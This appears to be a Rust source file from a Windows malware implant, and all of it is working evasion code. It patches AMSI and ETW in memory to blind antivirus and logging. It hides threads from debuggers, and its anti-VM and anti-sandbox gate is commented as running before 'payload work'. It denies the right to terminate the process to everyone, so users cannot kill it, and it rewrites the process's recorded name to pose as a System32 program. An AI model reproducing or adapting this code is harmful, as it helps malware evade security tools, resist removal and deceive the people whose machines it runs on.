// language: Rust, file: src/core/defense.rs
// ring3 defense — AMSI/ETW patches, anti-debug, anti-VM, process ACL, PEB rename
use windows::Win32::System::LibraryLoader::{GetModuleHandleA, GetProcAddress, LoadLibraryA};
use windows::Win32::System::Memory::{VirtualProtect, PAGE_PROTECTION_FLAGS, PAGE_EXECUTE_READWRITE, LocalFree};
use windows::Win32::System::Threading::{
    GetCurrentProcess, GetCurrentThread, GetTickCount64, GetThreadContext, CONTEXT,
    PROCESS_TERMINATE, PROCESS_SUSPEND_RESUME, PROCESS_VM_WRITE, PROCESS_CREATE_THREAD,
};
use windows::Win32::System::Diagnostics::Debug::CONTEXT_DEBUG_REGISTERS;
use windows::Win32::System::SystemInformation::{GetSystemInfo, SYSTEM_INFO};
use windows::Win32::System::Registry::{RegOpenKeyExA, RegQueryValueExA, HKEY_LOCAL_MACHINE, KEY_READ};
use windows::Win32::Security::{SetSecurityInfo, SE_KERNEL_OBJECT, PROTECTED_DACL_SECURITY_INFORMATION, ACL};
use windows::Win32::Security::Authorization::{
    BuildExplicitAccessWithNameW, SetEntriesInAclW, EXPLICIT_ACCESS_W,
    DENY_ACCESS, NO_INHERITANCE,
};
use windows::core::{w, PCSTR};
use obfstr::obfstr;
use std::ffi::CString;

// === AMSI + ETW patch (existing) ===
pub unsafe fn patch_amsi_etw() {
    // ETW: ntdll!EtwEventWrite -> xor eax,eax; ret
    if let Ok(ntdll) = GetModuleHandleA(PCSTR(obfstr!("ntdll.dll").as_ptr())) {
        if let Some(addr) = GetProcAddress(ntdll, PCSTR(obfstr!("EtwEventWrite").as_ptr())) {
            let mut old = PAGE_PROTECTION_FLAGS(0);
            let _ = VirtualProtect(addr as *const _, 3, PAGE_EXECUTE_READWRITE, &mut old);
            let patch: [u8; 3] = [0x33, 0xC0, 0xC3];
            std::ptr::copy_nonoverlapping(patch.as_ptr(), addr as *mut u8, 3);
            let _ = VirtualProtect(addr as *const _, 3, old, &mut old);
        }
    }
    // AMSI: amsi.dll!AmsiScanBuffer -> mov eax, E_INVALIDARG; ret 0x18
    if let Ok(amsi) = LoadLibraryA(PCSTR(obfstr!("amsi.dll").as_ptr())) {
        if let Some(addr) = GetProcAddress(amsi, PCSTR(obfstr!("AmsiScanBuffer").as_ptr())) {
            let mut old = PAGE_PROTECTION_FLAGS(0);
            let _ = VirtualProtect(addr as *const _, 8, PAGE_EXECUTE_READWRITE, &mut old);
            let patch: [u8; 8] = [0xB8, 0x57, 0x00, 0x07, 0x80, 0xC2, 0x18, 0x00];
            std::ptr::copy_nonoverlapping(patch.as_ptr(), addr as *mut u8, 8);
            let _ = VirtualProtect(addr as *const _, 8, old, &mut old);
        }
    }
}

// === ThreadHideFromDebugger (existing) ===
pub unsafe fn hide_threads() {
    if let Ok(ntdll) = GetModuleHandleA(PCSTR(obfstr!("ntdll.dll").as_ptr())) {
        if let Some(nt_set) = GetProcAddress(ntdll, PCSTR(obfstr!("NtSetInformationThread").as_ptr())) {
            let func: unsafe extern "system" fn(
                windows::Win32::Foundation::HANDLE, u32, *const core::ffi::c_void, u32
            ) -> i32 = std::mem::transmute(nt_set);
            let _ = func(GetCurrentThread(), 0x11, std::ptr::null(), 0);
        }
    }
}

// === NEW: anti-analysis gate — call before any payload work ===
pub fn safe_to_run() -> bool {
    if cfg!(target_arch = "x86_64") && peb_being_debugged() { return false; }
    if hw_breakpoints_present() { return false; }
    if vm_signature() { return false; }
    if sandbox_footprint() { return false; }
    true
}

#[cfg(target_arch = "x86_64")]
fn peb_being_debugged() -> bool {
    unsafe {
        let peb: usize;
        core::arch::asm!("mov {p}, gs:[0x60]", p = out(reg) peb);
        let being_debugged = *((peb + 0x02) as *const u8);
        let nt_global_flag = *((peb + 0xBC) as *const u32);
        being_debugged != 0 || (nt_global_flag & 0x70) != 0
    }
}

#[cfg(not(target_arch = "x86_64"))]
fn peb_being_debugged() -> bool { false }

fn hw_breakpoints_present() -> bool {
    unsafe {
        let mut ctx = CONTEXT::default();
        ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
        if GetThreadContext(GetCurrentThread(), &mut ctx).is_err() {
            return false;
        }
        ctx.Dr0 != 0 || ctx.Dr1 != 0 || ctx.Dr2 != 0 || ctx.Dr3 != 0
    }
}

fn vm_signature() -> bool {
    unsafe {
        let sub = CString::new("HARDWARE\\DESCRIPTION\\System\\BIOS").unwrap();
        let mut hkey = windows::Win32::System::Registry::HKEY::default();
        if RegOpenKeyExA(HKEY_LOCAL_MACHINE, PCSTR(sub.as_ptr()), 0, KEY_READ, &mut hkey).is_err() {
            return false;
        }
        for val in ["SystemManufacturer", "SystemProductName", "BIOSVendor"] {
            let name = CString::new(val).unwrap();
            let mut buf = [0u8; 64];
            let mut len = buf.len() as u32;
            let _ = RegQueryValueExA(
                hkey,
                PCSTR(name.as_ptr()),
                None,
                None,
                Some(buf.as_mut_ptr()),
                Some(&mut len),
            );
            let s = String::from_utf8_lossy(&buf[..len as usize]).to_lowercase();
            for sig in ["vmware", "qemu", "xen", "virtualbox", "hyper-v"] {
                if s.contains(sig) {
                    let _ = windows::Win32::System::Registry::RegCloseKey(hkey);
                    return true;
                }
            }
        }
        let _ = windows::Win32::System::Registry::RegCloseKey(hkey);
    }
    // check Sandboxie / analysis libs
    for dll in ["sbiedll.dll", "dbghelp.dll", "api_log.dll", "vboxhook.dll"] {
        let c = CString::new(dll).unwrap();
        unsafe {
            let h = GetModuleHandleA(PCSTR(c.as_ptr()));
            if !h.is_invalid() { return true; }
        }
    }
    false
}

fn sandbox_footprint() -> bool {
    unsafe {
        if GetTickCount64() < 30 * 60 * 1000 { return true; }   // uptime < 30min
        let mut si = SYSTEM_INFO::default();
        GetSystemInfo(&mut si);
        if si.dwNumberOfProcessors < 4 { return true; }
    }
    false
}

// === NEW: process protection — deny PROCESS_TERMINATE for EVERYONE ===
//   defeats: taskkill /F /PID, Task Manager End Task, PS Stop-Process
//   does NOT defeat: kernel-mode kill (admin with PPL driver)
pub fn protect_process() -> Result<(), ()> {
    unsafe {
        let mut ea: EXPLICIT_ACCESS_W = std::mem::zeroed();
        BuildExplicitAccessWithNameW(
            &mut ea,
            w!("EVERYONE"),
            PROCESS_TERMINATE | PROCESS_SUSPEND_RESUME | PROCESS_VM_WRITE | PROCESS_CREATE_THREAD,
            DENY_ACCESS,
            NO_INHERITANCE,
        );
        let mut new_dacl: *mut ACL = std::ptr::null_mut();
        if SetEntriesInAclW(1, &ea, std::ptr::null(), &mut new_dacl) != 0 {
            return Err(());
        }
        let r = SetSecurityInfo(
            GetCurrentProcess(),
            SE_KERNEL_OBJECT,
            PROTECTED_DACL_SECURITY_INFORMATION,
            None,
            None,
            Some(new_dacl as *const ACL),
            None,
        );
        let _ = LocalFree(Some(new_dacl as _));
        if r.is_err() { return Err(()); }
    }
    Ok(())
}

// === NEW: PEB rename — patch ImagePathName + CommandLine so Task Manager shows new name ===
#[cfg(target_arch = "x86_64")]
pub fn rename_peb(basename: &str) {
    let path = format!("C:\\Windows\\System32\\{}", basename);
    let w_vec: Vec<u16> = path.encode_utf16().chain(std::iter::once(0)).collect();
    let bytes_wo_null = (w_vec.len() - 1) * 2;
    unsafe {
        let peb: usize;
        core::arch::asm!("mov {p}, gs:[0x60]", p = out(reg) peb);
        let params = *((peb + 0x20) as *const usize);
        // ImagePathName: Length@+0x60, MaxLength@+0x62, Buffer@+0x68
        let img_max = *((params + 0x62) as *const u16) as usize;
        let img_buf = *((params + 0x68) as *const *mut u16);
        if bytes_wo_null + 2 <= img_max {
            std::ptr::copy_nonoverlapping(w_vec.as_ptr(), img_buf, w_vec.len());
            *((params + 0x60) as *mut u16) = bytes_wo_null as u16;
        }
        // CommandLine: Length@+0x70, MaxLength@+0x72, Buffer@+0x78
        let cmd_max = *((params + 0x72) as *const u16) as usize;
        let cmd_buf = *((params + 0x78) as *const *mut u16);
        if bytes_wo_null + 2 <= cmd_max {
            std::ptr::copy_nonoverlapping(w_vec.as_ptr(), cmd_buf, w_vec.len());
            *((params + 0x70) as *mut u16) = bytes_wo_null as u16;
        }
    }
}

#[cfg(not(target_arch = "x86_64"))]
pub fn rename_peb(_: &str) {}
